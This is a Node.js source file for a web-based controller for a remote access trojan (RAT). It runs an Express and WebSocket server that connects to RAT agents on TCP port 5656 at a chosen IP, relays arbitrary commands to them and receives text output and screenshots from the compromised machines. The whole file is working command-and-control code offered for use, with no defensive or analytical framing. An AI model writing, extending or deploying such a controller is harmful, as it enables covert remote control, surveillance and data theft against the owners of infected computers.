const express = require('express');
const WebSocket = require('ws');
const net = require('net');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 8080;
const RAT_SERVER_PORT = 5656;

// Serve static files
app.use(express.static('public'));

// Get local IP address
function getLocalIP() {
    const os = require('os');
    const interfaces = os.networkInterfaces();
    for (const name of Object.keys(interfaces)) {
        for (const iface of interfaces[name]) {
            if (iface.family === 'IPv4' && !iface.internal) {
                return iface.address;
            }
        }
    }
    return 'localhost';
}

// Create HTTP server
const server = app.listen(PORT, '0.0.0.0', () => {
    const localIP = getLocalIP();
    console.log(`========================================`);
    console.log(`Web RAT Controller Started`);
    console.log(`========================================`);
    console.log(`Local Access:   http://localhost:${PORT}`);
    console.log(`Network Access: http://${localIP}:${PORT}`);
    console.log(`========================================`);
    console.log(`From your phone/tablet, open browser and go to:`);
    console.log(`>>> http://${localIP}:${PORT} <<<`);
    console.log(`========================================`);
});

// Create WebSocket server
const wss = new WebSocket.Server({ server });

// Store active connections: webClient -> ratServer
const connections = new Map();

wss.on('connection', (ws) => {
    console.log('New web client connected');
    
    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            handleWebSocketMessage(ws, data);
        } catch (error) {
            console.error('Error parsing message:', error);
            ws.send(JSON.stringify({ 
                type: 'error', 
                message: 'Invalid message format' 
            }));
        }
    });
    
    ws.on('close', () => {
        console.log('Web client disconnected');
        // Close RAT server connection if exists
        const ratClient = connections.get(ws);
        if (ratClient) {
            ratClient.destroy();
            connections.delete(ws);
        }
    });
    
    ws.on('error', (error) => {
        console.error('WebSocket error:', error);
    });
});

function handleWebSocketMessage(ws, data) {
    switch (data.type) {
        case 'connect':
            connectToRATServer(ws, data.ip);
            break;
        case 'disconnect':
            disconnectFromRATServer(ws);
            break;
        case 'command':
            sendCommandToRAT(ws, data.command);
            break;
        default:
            ws.send(JSON.stringify({ 
                type: 'error', 
                message: 'Unknown command type' 
            }));
    }
}

function connectToRATServer(ws, ip) {
    // Check if already connected
    if (connections.has(ws)) {
        ws.send(JSON.stringify({ 
            type: 'error', 
            message: 'Already connected to a RAT server' 
        }));
        return;
    }
    
    const ratClient = new net.Socket();
    let buffer = Buffer.alloc(0);
    let expectedFileSize = 0;
    let receivingFile = false;
    
    ratClient.connect(RAT_SERVER_PORT, ip, () => {
        console.log(`Connected to RAT server at ${ip}:${RAT_SERVER_PORT}`);
        connections.set(ws, ratClient);
        
        ws.send(JSON.stringify({ 
            type: 'connected', 
            ip: ip,
            message: 'Successfully connected to RAT server' 
        }));
    });
    
    ratClient.on('data', (data) => {
        if (receivingFile) {
            // Receiving binary file data (screenshot)
            buffer = Buffer.concat([buffer, data]);
            
            if (buffer.length >= expectedFileSize) {
                // File complete
                const fileData = buffer.slice(0, expectedFileSize);
                const base64Data = fileData.toString('base64');
                
                ws.send(JSON.stringify({
                    type: 'file',
                    data: base64Data,
                    size: expectedFileSize
                }));
                
                // Reset for next message
                buffer = buffer.slice(expectedFileSize);
                receivingFile = false;
                expectedFileSize = 0;
            }
        } else {
            // Receiving text data
            const response = data.toString();
            
            // Check if this is a file size announcement (for screenshots)
            const sizeMatch = response.match(/^(\d+)\n$/);
            if (sizeMatch) {
                expectedFileSize = parseInt(sizeMatch[1]);
                receivingFile = true;
                buffer = Buffer.alloc(0);
                
                ws.send(JSON.stringify({
                    type: 'info',
                    message: `Receiving file: ${expectedFileSize} bytes`
                }));
            } else {
                // Regular text response
                ws.send(JSON.stringify({ 
                    type: 'response', 
                    data: response 
                }));
            }
        }
    });
    
    ratClient.on('error', (error) => {
        console.error('RAT connection error:', error);
        ws.send(JSON.stringify({ 
            type: 'error', 
            message: `Connection error: ${error.message}` 
        }));
        connections.delete(ws);
    });
    
    ratClient.on('close', () => {
        console.log('RAT server connection closed');
        ws.send(JSON.stringify({ 
            type: 'disconnected', 
            message: 'Disconnected from RAT server' 
        }));
        connections.delete(ws);
    });
}

function disconnectFromRATServer(ws) {
    const ratClient = connections.get(ws);
    if (ratClient) {
        ratClient.destroy();
        connections.delete(ws);
        ws.send(JSON.stringify({ 
            type: 'disconnected', 
            message: 'Disconnected from RAT server' 
        }));
    } else {
        ws.send(JSON.stringify({ 
            type: 'error', 
            message: 'Not connected to any RAT server' 
        }));
    }
}

function sendCommandToRAT(ws, command) {
    const ratClient = connections.get(ws);
    if (!ratClient) {
        ws.send(JSON.stringify({ 
            type: 'error', 
            message: 'Not connected to RAT server' 
        }));
        return;
    }
    
    try {
        ratClient.write(command + '\n');
        console.log(`Sent command to RAT: ${command}`);
    } catch (error) {
        ws.send(JSON.stringify({ 
            type: 'error', 
            message: `Failed to send command: ${error.message}` 
        }));
    }
}

// Handle graceful shutdown
process.on('SIGINT', () => {
    console.log('\nShutting down server...');
    
    // Close all RAT connections
    connections.forEach((ratClient) => {
        ratClient.destroy();
    });
    
    server.close(() => {
        console.log('Server closed');
        process.exit(0);
    });
});
